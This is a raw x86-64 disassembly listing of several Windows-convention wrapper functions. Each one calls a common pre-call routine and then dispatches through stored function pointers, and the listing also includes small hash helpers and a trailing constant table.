0000396e: ff 93 58 01 00 00          call qword ptr [rbx + 0x158]
00003974: 48 8b 5d f8                mov rbx, qword ptr [rbp - 8]
00003978: c9                         leave
00003979: c3                         ret
0000397a: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00003980: 48 8b 83 a8 01 00 00       mov rax, qword ptr [rbx + 0x1a8]
00003987: 45 31 c0                   xor r8d, r8d
0000398a: 31 d2                      xor edx, edx
0000398c: 48 c7 c1 ff ff ff ff       mov rcx, 0xffffffffffffffff
00003993: 48 89 44 24 20             mov qword ptr [rsp + 0x20], rax
00003998: e8 6e c6 ff ff             call 0xb
0000399d: e9 7a ff ff ff             jmp 0x391c
000039a2: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000039a8: 48 8b 83 a8 01 00 00       mov rax, qword ptr [rbx + 0x1a8]
000039af: 45 31 c0                   xor r8d, r8d
000039b2: 31 d2                      xor edx, edx
000039b4: 48 c7 c1 ff ff ff ff       mov rcx, 0xffffffffffffffff
000039bb: 48 89 44 24 20             mov qword ptr [rsp + 0x20], rax
000039c0: e8 46 c6 ff ff             call 0xb
000039c5: 48 8b 5d f8                mov rbx, qword ptr [rbp - 8]
000039c9: c9                         leave
000039ca: c3                         ret
000039cb: 90                         nop
000039cc: 90                         nop
000039cd: 90                         nop
000039ce: 90                         nop
000039cf: 90                         nop
000039d0: 41 89 c8                   mov r8d, ecx
000039d3: 0f be ca                   movsx ecx, dl
000039d6: 44 01 c1                   add ecx, r8d
000039d9: 89 c8                      mov eax, ecx
000039db: c1 e8 08                   shr eax, 8
000039de: 01 c8                      add eax, ecx
000039e0: 89 c1                      mov ecx, eax
000039e2: c1 e1 07                   shl ecx, 7
000039e5: 31 c8                      xor eax, ecx
000039e7: c3                         ret
000039e8: 90                         nop
000039e9: 90                         nop
000039ea: 90                         nop
000039eb: 90                         nop
000039ec: 90                         nop
000039ed: 90                         nop
000039ee: 90                         nop
000039ef: 90                         nop
000039f0: 41 89 c8                   mov r8d, ecx
000039f3: 0f b6 ca                   movzx ecx, dl
000039f6: 44 01 c1                   add ecx, r8d
000039f9: 89 c8                      mov eax, ecx
000039fb: c1 e8 08                   shr eax, 8
000039fe: 01 c8                      add eax, ecx
00003a00: 89 c1                      mov ecx, eax
00003a02: c1 e1 07                   shl ecx, 7
00003a05: 31 c8                      xor eax, ecx
00003a07: c3                         ret
00003a08: 90                         nop
00003a09: 90                         nop
00003a0a: 90                         nop
00003a0b: 90                         nop
00003a0c: 90                         nop
00003a0d: 90                         nop
00003a0e: 90                         nop
00003a0f: 90                         nop
00003a10: 55                         push rbp
00003a11: 48 89 e5                   mov rbp, rsp
00003a14: 41 55                      push r13
00003a16: 4d 89 c5                   mov r13, r8
00003a19: 41 54                      push r12
00003a1b: 49 89 d4                   mov r12, rdx
00003a1e: 57                         push rdi
00003a1f: 56                         push rsi
00003a20: 4c 89 ce                   mov rsi, r9
00003a23: 53                         push rbx
00003a24: 48 89 cb                   mov rbx, rcx
00003a27: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
00003a2b: 48 81 ec b0 00 00 00       sub rsp, 0xb0
00003a32: 48 8b 81 28 01 00 00       mov rax, qword ptr [rcx + 0x128]
00003a39: 48 8b 7d 30                mov rdi, qword ptr [rbp + 0x30]
00003a3d: 48 89 54 24 60             mov qword ptr [rsp + 0x60], rdx
00003a42: 48 8d 54 24 50             lea rdx, [rsp + 0x50]
00003a47: 48 89 44 24 50             mov qword ptr [rsp + 0x50], rax
00003a4c: 8b 45 38                   mov eax, dword ptr [rbp + 0x38]
00003a4f: 4c 89 44 24 68             mov qword ptr [rsp + 0x68], r8
00003a54: 4c 8d 44 24 4c             lea r8, [rsp + 0x4c]
00003a59: 48 89 84 24 80 00 00 00    mov qword ptr [rsp + 0x80], rax
00003a61: 8b 45 40                   mov eax, dword ptr [rbp + 0x40]
00003a64: c7 44 24 4c 00 00 00 00    mov dword ptr [rsp + 0x4c], 0
00003a6c: 48 c7 44 24 58 06 00 00 00 mov qword ptr [rsp + 0x58], 6
00003a75: 4c 89 4c 24 70             mov qword ptr [rsp + 0x70], r9
00003a7a: 48 89 7c 24 78             mov qword ptr [rsp + 0x78], rdi
00003a7f: 48 89 84 24 88 00 00 00    mov qword ptr [rsp + 0x88], rax
00003a87: e8 34 d9 ff ff             call 0x13c0
00003a8c: 8b 54 24 4c                mov edx, dword ptr [rsp + 0x4c]
00003a90: 85 d2                      test edx, edx
00003a92: 75 2c                      jne 0x3ac0
00003a94: 0f b7 83 78 01 00 00       movzx eax, word ptr [rbx + 0x178]
00003a9b: 66 85 c0                   test ax, ax
00003a9e: 75 30                      jne 0x3ad0
00003aa0: 8b 45 40                   mov eax, dword ptr [rbp + 0x40]
00003aa3: 49 89 f9                   mov r9, rdi
00003aa6: 49 89 f0                   mov r8, rsi
00003aa9: 4c 89 ea                   mov rdx, r13
00003aac: 4c 89 e1                   mov rcx, r12
00003aaf: 89 44 24 28                mov dword ptr [rsp + 0x28], eax
00003ab3: 8b 45 38                   mov eax, dword ptr [rbp + 0x38]
00003ab6: 89 44 24 20                mov dword ptr [rsp + 0x20], eax
00003aba: ff 93 28 01 00 00          call qword ptr [rbx + 0x128]
00003ac0: 48 8d 65 d8                lea rsp, [rbp - 0x28]
00003ac4: 5b                         pop rbx
00003ac5: 5e                         pop rsi
00003ac6: 5f                         pop rdi
00003ac7: 41 5c                      pop r12
00003ac9: 41 5d                      pop r13
00003acb: 5d                         pop rbp
00003acc: c3                         ret
00003acd: 0f 1f 00                   nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00003ad0: 89 44 24 30                mov dword ptr [rsp + 0x30], eax
00003ad4: 8b 45 40                   mov eax, dword ptr [rbp + 0x40]
00003ad7: 49 89 f9                   mov r9, rdi
00003ada: 49 89 f0                   mov r8, rsi
00003add: 48 8b 93 88 01 00 00       mov rdx, qword ptr [rbx + 0x188]
00003ae4: 4c 89 e1                   mov rcx, r12
00003ae7: 89 44 24 28                mov dword ptr [rsp + 0x28], eax
00003aeb: 8b 45 38                   mov eax, dword ptr [rbp + 0x38]
00003aee: 48 89 54 24 38             mov qword ptr [rsp + 0x38], rdx
00003af3: 4c 89 ea                   mov rdx, r13
00003af6: 89 44 24 20                mov dword ptr [rsp + 0x20], eax
00003afa: e8 0a c5 ff ff             call 9
00003aff: 48 8d 65 d8                lea rsp, [rbp - 0x28]
00003b03: 5b                         pop rbx
00003b04: 5e                         pop rsi
00003b05: 5f                         pop rdi
00003b06: 41 5c                      pop r12
00003b08: 41 5d                      pop r13
00003b0a: 5d                         pop rbp
00003b0b: c3                         ret
00003b0c: 90                         nop
00003b0d: 90                         nop
00003b0e: 90                         nop
00003b0f: 90                         nop
00003b10: 55                         push rbp
00003b11: 48 89 e5                   mov rbp, rsp
00003b14: 41 55                      push r13
00003b16: 45 89 c5                   mov r13d, r8d
00003b19: 41 54                      push r12
00003b1b: 49 89 d4                   mov r12, rdx
00003b1e: 57                         push rdi
00003b1f: 56                         push rsi
00003b20: 4c 89 ce                   mov rsi, r9
00003b23: 53                         push rbx
00003b24: 48 89 cb                   mov rbx, rcx
00003b27: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
00003b2b: 48 81 ec b0 00 00 00       sub rsp, 0xb0
00003b32: 48 8b 81 48 01 00 00       mov rax, qword ptr [rcx + 0x148]
00003b39: 48 8b 7d 30                mov rdi, qword ptr [rbp + 0x30]
00003b3d: 48 89 54 24 60             mov qword ptr [rsp + 0x60], rdx
00003b42: 48 8d 54 24 50             lea rdx, [rsp + 0x50]
00003b47: 48 89 44 24 50             mov qword ptr [rsp + 0x50], rax
00003b4c: 44 89 c0                   mov eax, r8d
00003b4f: 4c 8d 44 24 4c             lea r8, [rsp + 0x4c]
00003b54: 48 89 44 24 68             mov qword ptr [rsp + 0x68], rax
00003b59: 8b 45 38                   mov eax, dword ptr [rbp + 0x38]
00003b5c: c7 44 24 4c 00 00 00 00    mov dword ptr [rsp + 0x4c], 0
00003b64: 48 89 84 24 80 00 00 00    mov qword ptr [rsp + 0x80], rax
00003b6c: 8b 45 40                   mov eax, dword ptr [rbp + 0x40]
00003b6f: 48 c7 44 24 58 06 00 00 00 mov qword ptr [rsp + 0x58], 6
00003b78: 4c 89 4c 24 70             mov qword ptr [rsp + 0x70], r9
00003b7d: 48 89 7c 24 78             mov qword ptr [rsp + 0x78], rdi
00003b82: 48 89 84 24 88 00 00 00    mov qword ptr [rsp + 0x88], rax
00003b8a: e8 31 d8 ff ff             call 0x13c0
00003b8f: 8b 54 24 4c                mov edx, dword ptr [rsp + 0x4c]
00003b93: 85 d2                      test edx, edx
00003b95: 75 2c                      jne 0x3bc3
00003b97: 0f b7 83 7c 01 00 00       movzx eax, word ptr [rbx + 0x17c]
00003b9e: 66 85 c0                   test ax, ax
00003ba1: 75 2d                      jne 0x3bd0
00003ba3: 8b 45 40                   mov eax, dword ptr [rbp + 0x40]
00003ba6: 49 89 f9                   mov r9, rdi
00003ba9: 49 89 f0                   mov r8, rsi
00003bac: 44 89 ea                   mov edx, r13d
00003baf: 4c 89 e1                   mov rcx, r12
00003bb2: 89 44 24 28                mov dword ptr [rsp + 0x28], eax
00003bb6: 8b 45 38                   mov eax, dword ptr [rbp + 0x38]
00003bb9: 89 44 24 20                mov dword ptr [rsp + 0x20], eax
00003bbd: ff 93 48 01 00 00          call qword ptr [rbx + 0x148]
00003bc3: 48 8d 65 d8                lea rsp, [rbp - 0x28]
00003bc7: 5b                         pop rbx
00003bc8: 5e                         pop rsi
00003bc9: 5f                         pop rdi
00003bca: 41 5c                      pop r12
00003bcc: 41 5d                      pop r13
00003bce: 5d                         pop rbp
00003bcf: c3                         ret
00003bd0: 89 44 24 30                mov dword ptr [rsp + 0x30], eax
00003bd4: 8b 45 40                   mov eax, dword ptr [rbp + 0x40]
00003bd7: 49 89 f9                   mov r9, rdi
00003bda: 49 89 f0                   mov r8, rsi
00003bdd: 48 8b 93 98 01 00 00       mov rdx, qword ptr [rbx + 0x198]
00003be4: 4c 89 e1                   mov rcx, r12
00003be7: 89 44 24 28                mov dword ptr [rsp + 0x28], eax
00003beb: 8b 45 38                   mov eax, dword ptr [rbp + 0x38]
00003bee: 48 89 54 24 38             mov qword ptr [rsp + 0x38], rdx
00003bf3: 44 89 ea                   mov edx, r13d
00003bf6: 89 44 24 20                mov dword ptr [rsp + 0x20], eax
00003bfa: e8 12 c4 ff ff             call 0x11
00003bff: 48 8d 65 d8                lea rsp, [rbp - 0x28]
00003c03: 5b                         pop rbx
00003c04: 5e                         pop rsi
00003c05: 5f                         pop rdi
00003c06: 41 5c                      pop r12
00003c08: 41 5d                      pop r13
00003c0a: 5d                         pop rbp
00003c0b: c3                         ret
00003c0c: 90                         nop
00003c0d: 90                         nop
00003c0e: 90                         nop
00003c0f: 90                         nop
00003c10: 55                         push rbp
00003c11: 48 89 e5                   mov rbp, rsp
00003c14: 41 55                      push r13
00003c16: 4d 89 c5                   mov r13, r8
00003c19: 41 54                      push r12
00003c1b: 49 89 d4                   mov r12, rdx
00003c1e: 57                         push rdi
00003c1f: 56                         push rsi
00003c20: 4c 89 ce                   mov rsi, r9
00003c23: 53                         push rbx
00003c24: 48 89 cb                   mov rbx, rcx
00003c27: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
00003c2b: 48 81 ec b0 00 00 00       sub rsp, 0xb0
00003c32: 48 8b 81 30 01 00 00       mov rax, qword ptr [rcx + 0x130]
00003c39: 48 8b 7d 38                mov rdi, qword ptr [rbp + 0x38]
00003c3d: 48 89 54 24 60             mov qword ptr [rsp + 0x60], rdx
00003c42: 48 8d 54 24 50             lea rdx, [rsp + 0x50]
00003c47: 48 89 44 24 50             mov qword ptr [rsp + 0x50], rax
00003c4c: 8b 45 30                   mov eax, dword ptr [rbp + 0x30]
00003c4f: 4c 89 44 24 68             mov qword ptr [rsp + 0x68], r8
00003c54: 4c 8d 44 24 4c             lea r8, [rsp + 0x4c]
00003c59: c7 44 24 4c 00 00 00 00    mov dword ptr [rsp + 0x4c], 0
00003c61: 48 c7 44 24 58 05 00 00 00 mov qword ptr [rsp + 0x58], 5
00003c6a: 4c 89 4c 24 70             mov qword ptr [rsp + 0x70], r9
00003c6f: 48 89 44 24 78             mov qword ptr [rsp + 0x78], rax
00003c74: 48 89 bc 24 80 00 00 00    mov qword ptr [rsp + 0x80], rdi
00003c7c: e8 3f d7 ff ff             call 0x13c0
00003c81: 8b 54 24 4c                mov edx, dword ptr [rsp + 0x4c]
00003c85: 85 d2                      test edx, edx
00003c87: 75 24                      jne 0x3cad
00003c89: 0f b7 83 7a 01 00 00       movzx eax, word ptr [rbx + 0x17a]
00003c90: 66 85 c0                   test ax, ax
00003c93: 75 2b                      jne 0x3cc0
00003c95: 48 89 7c 24 20             mov qword ptr [rsp + 0x20], rdi
00003c9a: 44 8b 4d 30                mov r9d, dword ptr [rbp + 0x30]
00003c9e: 49 89 f0                   mov r8, rsi
00003ca1: 4c 89 ea                   mov rdx, r13
00003ca4: 4c 89 e1                   mov rcx, r12
00003ca7: ff 93 30 01 00 00          call qword ptr [rbx + 0x130]
00003cad: 48 8d 65 d8                lea rsp, [rbp - 0x28]
00003cb1: 5b                         pop rbx
00003cb2: 5e                         pop rsi
00003cb3: 5f                         pop rdi
00003cb4: 41 5c                      pop r12
00003cb6: 41 5d                      pop r13
00003cb8: 5d                         pop rbp
00003cb9: c3                         ret
00003cba: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00003cc0: 48 89 7c 24 20             mov qword ptr [rsp + 0x20], rdi
00003cc5: 44 8b 4d 30                mov r9d, dword ptr [rbp + 0x30]
00003cc9: 49 89 f0                   mov r8, rsi
00003ccc: 4c 89 e1                   mov rcx, r12
00003ccf: 48 8b 93 90 01 00 00       mov rdx, qword ptr [rbx + 0x190]
00003cd6: 89 44 24 28                mov dword ptr [rsp + 0x28], eax
00003cda: 48 89 54 24 30             mov qword ptr [rsp + 0x30], rdx
00003cdf: 4c 89 ea                   mov rdx, r13
00003ce2: e8 26 c3 ff ff             call 0xd
00003ce7: 48 8d 65 d8                lea rsp, [rbp - 0x28]
00003ceb: 5b                         pop rbx
00003cec: 5e                         pop rsi
00003ced: 5f                         pop rdi
00003cee: 41 5c                      pop r12
00003cf0: 41 5d                      pop r13
00003cf2: 5d                         pop rbp
00003cf3: c3                         ret
00003cf4: 90                         nop
00003cf5: 90                         nop
00003cf6: 90                         nop
00003cf7: 90                         nop
00003cf8: 90                         nop
00003cf9: 90                         nop
00003cfa: 90                         nop
00003cfb: 90                         nop
00003cfc: 90                         nop
00003cfd: 90                         nop
00003cfe: 90                         nop
00003cff: 90                         nop
00003d00: 48 83 ec 48                sub rsp, 0x48
00003d04: 0f b7 81 b8 01 00 00       movzx eax, word ptr [rcx + 0x1b8]
00003d0b: 49 89 d2                   mov r10, rdx
00003d0e: 44 89 c2                   mov edx, r8d
00003d11: 4c 8b 5c 24 78             mov r11, qword ptr [rsp + 0x78]
00003d16: 4d 89 c8                   mov r8, r9
00003d19: 44 8b 4c 24 70             mov r9d, dword ptr [rsp + 0x70]
00003d1e: 66 85 c0                   test ax, ax
00003d21: 75 1d                      jne 0x3d40
00003d23: 4c 89 5c 24 70             mov qword ptr [rsp + 0x70], r11
00003d28: 48 8b 81 b0 01 00 00       mov rax, qword ptr [rcx + 0x1b0]
00003d2f: 4c 89 d1                   mov rcx, r10
00003d32: 48 83 c4 48                add rsp, 0x48
00003d36: ff e0                      jmp rax
00003d38: 0f 1f 84 00 00 00 00 00    nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00003d40: 48 8b 89 c0 01 00 00       mov rcx, qword ptr [rcx + 0x1c0]
00003d47: 89 44 24 28                mov dword ptr [rsp + 0x28], eax
00003d4b: 4c 89 5c 24 20             mov qword ptr [rsp + 0x20], r11
00003d50: 48 89 4c 24 30             mov qword ptr [rsp + 0x30], rcx
00003d55: 4c 89 d1                   mov rcx, r10
00003d58: e8 b2 c2 ff ff             call 0xf
00003d5d: 48 83 c4 48                add rsp, 0x48
00003d61: c3                         ret
00003d62: 90                         nop
00003d63: 90                         nop
00003d64: 90                         nop
00003d65: 90                         nop
00003d66: 90                         nop
00003d67: 90                         nop
00003d68: 90                         nop
00003d69: 90                         nop
00003d6a: 90                         nop
00003d6b: 90                         nop
00003d6c: 90                         nop
00003d6d: 90                         nop
00003d6e: 90                         nop
00003d6f: 90                         nop
00003d70: 55                         push rbp
00003d71: 48 89 e5                   mov rbp, rsp
00003d74: 41 57                      push r15
00003d76: 41 56                      push r14
00003d78: 41 55                      push r13
00003d7a: 4d 89 c5                   mov r13, r8
00003d7d: 41 54                      push r12
00003d7f: 49 89 d4                   mov r12, rdx
00003d82: 57                         push rdi
00003d83: 4c 89 cf                   mov rdi, r9
00003d86: 56                         push rsi
00003d87: 53                         push rbx
00003d88: 48 89 cb                   mov rbx, rcx
00003d8b: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
00003d8f: 48 81 ec d0 00 00 00       sub rsp, 0xd0
00003d96: 48 8b 75 30                mov rsi, qword ptr [rbp + 0x30]
00003d9a: 4c 8b 75 50                mov r14, qword ptr [rbp + 0x50]
00003d9e: 48 8b 81 50 01 00 00       mov rax, qword ptr [rcx + 0x150]
00003da5: 4c 8b 7d 58                mov r15, qword ptr [rbp + 0x58]
00003da9: 48 89 94 24 80 00 00 00    mov qword ptr [rsp + 0x80], rdx
00003db1: 48 8d 54 24 70             lea rdx, [rsp + 0x70]
00003db6: 4c 89 84 24 88 00 00 00    mov qword ptr [rsp + 0x88], r8
00003dbe: 4c 8d 44 24 6c             lea r8, [rsp + 0x6c]
00003dc3: 48 89 44 24 70             mov qword ptr [rsp + 0x70], rax
00003dc8: 48 8b 45 38                mov rax, qword ptr [rbp + 0x38]
00003dcc: c7 44 24 6c 00 00 00 00    mov dword ptr [rsp + 0x6c], 0
00003dd4: 48 89 84 24 a0 00 00 00    mov qword ptr [rsp + 0xa0], rax
00003ddc: 48 8b 45 40                mov rax, qword ptr [rbp + 0x40]
00003de0: 48 c7 44 24 78 09 00 00 00 mov qword ptr [rsp + 0x78], 9
00003de9: 48 89 84 24 a8 00 00 00    mov qword ptr [rsp + 0xa8], rax
00003df1: 8b 45 48                   mov eax, dword ptr [rbp + 0x48]
00003df4: 4c 89 8c 24 90 00 00 00    mov qword ptr [rsp + 0x90], r9
00003dfc: 48 89 b4 24 98 00 00 00    mov qword ptr [rsp + 0x98], rsi
00003e04: 48 89 84 24 b0 00 00 00    mov qword ptr [rsp + 0xb0], rax
00003e0c: 4c 89 b4 24 b8 00 00 00    mov qword ptr [rsp + 0xb8], r14
00003e14: 4c 89 bc 24 c0 00 00 00    mov qword ptr [rsp + 0xc0], r15
00003e1c: e8 9f d5 ff ff             call 0x13c0
00003e21: 8b 54 24 6c                mov edx, dword ptr [rsp + 0x6c]
00003e25: 85 d2                      test edx, edx
00003e27: 75 41                      jne 0x3e6a
00003e29: 0f b7 83 7e 01 00 00       movzx eax, word ptr [rbx + 0x17e]
00003e30: 66 85 c0                   test ax, ax
00003e33: 75 4b                      jne 0x3e80
00003e35: 8b 45 48                   mov eax, dword ptr [rbp + 0x48]
00003e38: 4c 89 7c 24 40             mov qword ptr [rsp + 0x40], r15
00003e3d: 49 89 f1                   mov r9, rsi
00003e40: 49 89 f8                   mov r8, rdi
00003e43: 4c 89 74 24 38             mov qword ptr [rsp + 0x38], r14
00003e48: 4c 89 ea                   mov rdx, r13
00003e4b: 4c 89 e1                   mov rcx, r12
00003e4e: 89 44 24 30                mov dword ptr [rsp + 0x30], eax
00003e52: 48 8b 45 40                mov rax, qword ptr [rbp + 0x40]
00003e56: 48 89 44 24 28             mov qword ptr [rsp + 0x28], rax
00003e5b: 48 8b 45 38                mov rax, qword ptr [rbp + 0x38]
00003e5f: 48 89 44 24 20             mov qword ptr [rsp + 0x20], rax
00003e64: ff 93 50 01 00 00          call qword ptr [rbx + 0x150]
00003e6a: 48 8d 65 c8                lea rsp, [rbp - 0x38]
00003e6e: 5b                         pop rbx
00003e6f: 5e                         pop rsi
00003e70: 5f                         pop rdi
00003e71: 41 5c                      pop r12
00003e73: 41 5d                      pop r13
00003e75: 41 5e                      pop r14
00003e77: 41 5f                      pop r15
00003e79: 5d                         pop rbp
00003e7a: c3                         ret
00003e7b: 0f 1f 44 00 00             nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00003e80: 89 44 24 48                mov dword ptr [rsp + 0x48], eax
00003e84: 8b 45 48                   mov eax, dword ptr [rbp + 0x48]
00003e87: 49 89 f1                   mov r9, rsi
00003e8a: 49 89 f8                   mov r8, rdi
00003e8d: 48 8b 93 a0 01 00 00       mov rdx, qword ptr [rbx + 0x1a0]
00003e94: 4c 89 7c 24 40             mov qword ptr [rsp + 0x40], r15
00003e99: 4c 89 e1                   mov rcx, r12
00003e9c: 89 44 24 30                mov dword ptr [rsp + 0x30], eax
00003ea0: 48 8b 45 40                mov rax, qword ptr [rbp + 0x40]
00003ea4: 48 89 54 24 50             mov qword ptr [rsp + 0x50], rdx
00003ea9: 4c 89 ea                   mov rdx, r13
00003eac: 48 89 44 24 28             mov qword ptr [rsp + 0x28], rax
00003eb1: 48 8b 45 38                mov rax, qword ptr [rbp + 0x38]
00003eb5: 4c 89 74 24 38             mov qword ptr [rsp + 0x38], r14
00003eba: 48 89 44 24 20             mov qword ptr [rsp + 0x20], rax
00003ebf: e8 4f c1 ff ff             call 0x13
00003ec4: eb a4                      jmp 0x3e6a
00003ec6: 90                         nop
00003ec7: 90                         nop
00003ec8: 90                         nop
00003ec9: 90                         nop
00003eca: 90                         nop
00003ecb: 90                         nop
00003ecc: 90                         nop
00003ecd: 90                         nop
00003ece: 90                         nop
00003ecf: 90                         nop

; --- trailing constant table at 0x3ed0 (32 bytes) ---
00003ed0: ff ff ff ff ff ff ff ff 00 00 00 00 00 00 00 00
00003ee0: ff ff ff ff ff ff ff ff 00 00 00 00 00 00 00 00
